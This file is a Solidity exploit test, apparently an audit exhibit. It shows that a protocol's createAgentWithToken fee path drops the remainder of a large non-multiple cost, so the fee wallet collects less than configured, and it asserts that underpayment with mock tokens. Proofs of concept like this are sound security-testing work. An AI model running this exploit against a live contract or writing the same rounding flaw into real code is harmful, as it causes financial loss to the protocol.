// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9118_L09_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 cost = 10099; // 100*100 + 99, large non-multiple
        address attacker = address(0xA77AC4);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Owner configures payment token and large cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Fund attacker and approve
        mockToken.mint(attacker, cost * 10);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker creates agent with token
        bytes32 pid = keccak256("proj_large_cost");
        vm.prank(attacker);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        // Harmful outcome: protocol undercollects (remainder dropped)
        uint256 collected = mockToken.balanceOf(FEE_WALLET);
        assertLt(collected, cost, "no underpayment: full cost was collected");
    }
}
